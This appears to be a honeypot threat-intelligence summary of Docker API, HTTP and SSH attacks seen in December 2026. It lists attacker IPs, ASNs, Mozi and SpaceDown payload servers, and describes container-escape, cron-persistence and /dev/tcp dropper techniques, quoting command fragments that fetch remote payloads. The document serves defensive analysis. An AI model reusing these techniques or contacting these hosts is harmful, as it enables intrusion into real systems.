# 10 — Deployment on other ports (Docker `:2375`, HTTP/S `:80/:443/:8080`, SSH `:22`)

This folder summarizes all deployment and container-escape attempts observed **outside Telnet and ADB**, with static analysis of the decoded payloads and the extracted IPs, ASNs and C2s.

---

## 1. Docker Engine API (`2375/tcp`) — Container Escape & Cron Persistence
*(In addition to the `XMRig` crypto miner from `176.65.144.5` already documented in `05_Docker_CryptoMiner_XMRig/`)*

| Source IP | Geo / ASN | Date (UTC) | Image & Technique | Static payload analysis |
|---|---|---|---|---|
| **`111.53.59.190`** | Liuxiang, CN (`AS56042` China Mobile) | `2026-12-02 23:00` | `alpine` + `chroot /mnt/` | **Bash `/dev/tcp` dropper (`vurl()`)** in base64 (TeamTNT/Kinsing style): opens a plain HTTP socket via `exec 3<>"/dev/tcp/${host}/80"` without `curl`/`wget` to download the payload onto the host. |
| **`39.107.104.228`** | Beijing, CN (`AS37963` Alibaba Cloud) | `2026-12-03 14:15` | `alpine` + `chroot /mnt/` | **Cron persistence + base64 dropper**: installs `curl` (`apt`/`yum`) and writes `* * * * * root echo <b64>` (`curl -fsSL http...`) to run a downloader every minute on the host. |
| **`220.181.1.163`** | Beijing, CN (`AS23724` China Telecom) | `2026-12-03 15:35` | `alpine` + `chroot /mnt/` | Same base64 cron dropper as `39.107.104.228` (`curl -fsSL http...`), same campaign. |
| **`45.234.138.141`** | Palmas, BR (`AS266356` Pronto Fibra) | `2026-12-01 21:44–22:12` | `alpine`, `busybox`, `fin-edge/scada-gateway`, `obj:latest` (`Binds: /:/host`, `Privileged: true`) | **Escape-verification harness**: 20+ containers in a row testing reads of `/host/etc/shadow`, `/host/root/.ssh` and writes to `/host/tmp/.obj...`. |
| **`205.147.17.12`** | Oslo, NO (`AS208172` ProtonVPN) | `2026-12-03 15:02–18:49` | `alpine:latest` (`sleep 30` + `/exec` + `DELETE ?force=true`) | 4 containers created, tested and removed within 9s behind ProtonVPN. |
| **`31.77.170.73`** | Amsterdam, NL (`AS218731`) | `2026-12-03 06:03` | `alpine:latest` (`Binds: /:/host`, `Privileged: true`, `sleep 90`) | Privileged container with the host root mounted for interactive access. |

---

## 2. HTTP / HTTPS (`80`, `443`, `8080`) — IoT Botnet Droppers
| Source IP | Payload server / C2 | Geo / ASN | Family |
|---|---|---|---|
| `23.132.164.233` | **`31.56.209.34`** (`/SpaceDown/bin.arm7`) | Amsterdam, NL (`AS209373` Swissnet LLC) | **SpaceDown** (ARMv7 botnet) |
| `187.87.144.234` | **`217.60.102.5`** (`/sh`) | — | HTTPS shell dropper |
| `223.123.34.68` | **`223.123.34.68:39676`** (`/Mozi.m`) | Islamabad, PK (`AS138423` CMPak) | **Mozi.m** (same `/24` as `223.123.34.231`) |
| `176.74.71.237` | **`176.74.71.237:37799`** (`/Mozi.a`) | Kutaisi, GE (`AS34797` System Net Ltd) | **Mozi.a** |
| `72.255.33.24` | **`72.255.33.24:47412`** (`/Mozi.a`) | — | **Mozi.a** |

---

## 3. SSH (`22/tcp` → `2222/tcp`)
- **`61.83.12.166`** (Geoje-si, South Korea, `AS4766` Korea Telecom, `2026-12-03 02:12 UTC`): direct upload attempt via **`scp -t /tmp/0Btd8XV1`**.
- **Note**: no other SSH IP completed the download of an executable binary in the last 48h (Go SSH bots such as RapidFox stopped at the recon/deep-audit phase).
